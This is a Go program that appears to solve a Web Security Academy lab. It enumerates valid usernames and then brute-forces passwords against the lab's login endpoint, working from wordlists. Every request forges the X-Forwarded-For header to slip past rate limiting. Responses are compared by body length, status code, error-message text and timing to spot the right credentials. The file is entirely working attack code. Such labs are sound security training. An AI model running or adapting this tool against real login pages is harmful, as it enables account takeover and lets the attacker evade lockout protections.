package main

import (
	"bytes"
	"fmt"
	"io"
	"log"
	"mime/multipart"
	"net/http"
	"net/http/cookiejar"
	"os"
	"regexp"
	"strconv"
	"strings"
	"time"
)

var url = "https://0a530096031a9ccc84aab5ea00b200ab.web-security-academy.net/login"

func writeFields(writer *multipart.Writer, textFields map[string]string) {
	for key, val := range textFields {
		if err := writer.WriteField(key, val); err != nil {
			log.Fatalf("add field: %q: %v", key, err)
		}
	}
	if err := writer.Close(); err != nil {
		log.Fatalf("close writer: %v", err)
	}
}

func createClient() *http.Client {
	jar, err := cookiejar.New(nil)
	if err != nil {
		log.Fatalf("create cookie jar: %v", err)
	}

	client := &http.Client{
		Timeout: 10 * time.Second,
		Jar:     jar,
	}
	return client
}

func readLines(filePath string) []string {
	data, err := os.ReadFile(filePath)
	if err != nil {
		log.Fatalf("read file: %s, %v", filePath, err)
	}

	lines := strings.Split(strings.TrimRight(string(data), "\n"), "\n")
	return lines
}

func sendRequest(client *http.Client, url string, body *bytes.Buffer, headers map[string]string) (*http.Response, []byte, time.Duration) {
	req, err := http.NewRequest(http.MethodPost, url, body)
	if err != nil {
		log.Fatalf("create request: %v", err)
	}

	for key, val := range headers {
		req.Header.Set(key, val)
	}

	start := time.Now()
	resp, err := client.Do(req)
	if err != nil {
		log.Fatalf("send request: %v", err)
	}

	content, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if err != nil {
		log.Fatalf("read response body: %v", err)
	}

	return resp, content, time.Since(start)
}

// How Metric Scores
// For each metirc, find the size of its smallest bucket (minSize). If minSize == -1, skip the metric (no observations).
// Give every candidate in those smallest buckets credit from that metric.
// A simple weight is 1 / float64(bucketSize): a singleton bucket earns 1.0, a size-2 bucket earns 0.5, etc.
// This treats len(bucket) == 1 as a strong signal without forcing every metric to agree.
// Sum the weights across metrics so candidateScores[c] += 1 / bucketSize
//  - Track a candidateEvidence map storing which metrics contributed (for diagnostics).
//  - Pick the candidate with the highest score. If two candidates tie (within a tiny epsilon), log that manual verification
//    is needed.
//  - Optionally require a minimum score (e.g. > 1.0) so you don’t return a value if every metric has very large buckets.
//  - Return *string plus the score/evidence if you want to print them.

func inferCandidate(metrics []*Metric) []string {
	candidateScores := make(map[string]float64)
	candidateEvidence := make(map[string][]string)

	for i := range metrics {
		metric := metrics[i]
		fmt.Printf("metric[%s] buckets:\n", metric.Name)

		var minBucket []string
		for bucket, entries := range metric.Groups {
			fmt.Printf("  %s -> %v\n", bucket, entries)
			if minBucket == nil || len(entries) < len(minBucket) {
				minBucket = entries
			}
		}

		// skip the following logic if Groups is empty
		if minBucket == nil {
			continue
		}
		score := 1.0 / float64(len(minBucket))
		for _, entry := range minBucket {
			candidateScores[entry] += score
			candidateEvidence[entry] = append(candidateEvidence[entry], metric.Name)
		}

	}

	var finalCandidates []string
	var minimumRequiredScore float64 = 0.5

	for candidate, score := range candidateScores {
		if score > minimumRequiredScore {
			finalCandidates = append(finalCandidates, candidate)
		}
	}

	if len(finalCandidates) > 1 {
		fmt.Printf("ambiguous candidates found across metrics: %v", finalCandidates)
	}

	return finalCandidates
}

type Observation struct {
	Response *http.Response
	Body     []byte
	Latency  time.Duration
}

// Metric captures one dimension we can use to tell responses apart (body size, status code, etc.).
type Metric struct {
	Name     string
	Observe  func(line string, ob Observation) (string, bool)
	Finalize func()
	Groups   map[string][]string
}

func NewMetric(name string, observe func(line string, ob Observation) (string, bool)) *Metric {
	return &Metric{
		Name:     name,
		Observe:  observe,
		Finalize: nil,
		Groups:   make(map[string][]string),
	}
}

func NewLatencyMetric() *Metric {
	type sample struct {
		line    string
		latency time.Duration
	}
	var samples []sample

	metric := &Metric{
		Name: "Latency",
		Observe: func(line string, ob Observation) (string, bool) {
			samples = append(samples, sample{line: line, latency: ob.Latency})
			return "", false
		},
		Groups: make(map[string][]string),
	}
  metric.Finalize = func() {
    if len(samples) == 0 {
      return
    }
    slowest := samples[0]
    for _, s := range samples[1:] {
      if s.latency > slowest.latency {
        slowest = s
      }
    }
    metric.Groups["slowest"] = []string{slowest.line}
  }
	return metric
}

type EnumDefault struct {
	Username string
	Password string
}

func enum(filePath string, enumDefault *EnumDefault, enumType string, metrics []*Metric) []string {
	if len(metrics) == 0 {
		log.Fatalf("no metrics provided for enum type %s", enumType)
	}

	// Make sure every metric has a bucket map; we mutate these while iterating.
	for i := range metrics {
		if metrics[i].Groups == nil {
			metrics[i].Groups = make(map[string][]string)
		}
	}

	client := createClient()
	// retrieve session cookie
	resp, err := client.Get(url)
	if err != nil {
		fmt.Printf("get url: %v", err)
	}
	// When you use Go’s http.Client, it keeps the underlying TCP connections alive so later requests to the same host can reuse them. That way the client avoids paying the setup cost (DNS, TCP handshake, TLS negotiation) for every request. For reuse to work, each response body has to be read to completion (or explicitly closed) so the connection goes back into the pool. If you bail out without closing/draining the body, that connection is stuck in limbo and can’t be reused.
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()

	textFields := map[string]string{
		"username": "user",
		"password": "pass",
	}

	if enumDefault != nil {
		if enumDefault.Username != "" {
			textFields["username"] = enumDefault.Username
		}
		if enumDefault.Password != "" {
			textFields["password"] = enumDefault.Password
		}
	}

	lines := readLines(filePath)

	for idx, line := range lines {
		textFields[enumType] = line

		body := &bytes.Buffer{}
		writer := multipart.NewWriter(body)

		writeFields(writer, textFields)

		//  203.0.113.0/24 is one of the RFC 5737 documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24). They’re reserved for examples —no real hosts should use them
		// spoofedIP := fmt.Sprintf("203.0.113.%d", (idx%254)+1)
		spoofedIP := fmt.Sprintf("203.0.%d.%d", (idx/256)%256, (idx%254)+1)

		headers := map[string]string{"X-Forwarded-For": spoofedIP, "Content-Type": writer.FormDataContentType()}

		resp, content, latency := sendRequest(client, url, body, headers)

		ob := Observation{Response: resp, Body: content, Latency: latency}

		// fmt.Printf("[%d] %s -> %d\n", resp.StatusCode, line, len(content))

		for i := range metrics {
			if metrics[i].Observe == nil {
				continue
			}
			if bucket, ok := metrics[i].Observe(line, ob); ok {
				metrics[i].Groups[bucket] = append(metrics[i].Groups[bucket], line)
			}
		}
	}

	for i := range metrics {
		if metrics[i].Finalize != nil {
			metrics[i].Finalize()
		}
	}

	candidate := inferCandidate(metrics)
	return candidate
}

func defaultMetrics() []*Metric {
	// Body length is still a useful baseline, but pairing it with the status code shows
	// how multiple metrics can be combined without changing the enum logic.
	return []*Metric{
		NewMetric("body-length", func(_ string, ob Observation) (string, bool) {
			return strconv.Itoa(len(ob.Body)), true
		}),
		NewMetric("status-code", func(_ string, ob Observation) (string, bool) {
			return strconv.Itoa(ob.Response.StatusCode), true
		}),
		NewMetric("error-message", func(_ string, ob Observation) (string, bool) {
			re := regexp.MustCompile(`<p class=is-warning[^>]*>(.*?)</p>`)
			matches := re.FindSubmatch(ob.Body)
			if len(matches) > 1 {
				text := string(matches[1])
				return text, true
			}
			return "", false
		}),
		NewLatencyMetric(),
	}
}

func main() {
	fmt.Printf("Enumerating username...\n")
	usernames := enum("usernames.txt", &EnumDefault{Username: "user", Password: "pass"}, "username", defaultMetrics())
	fmt.Printf("\nFound username candidates: %s\n", usernames)

	fmt.Printf("Enumerating password...\n")
	for _, username := range usernames {
		enum("passwords.txt", &EnumDefault{Username: username, Password: "pass"}, "password", defaultMetrics())
	}
}
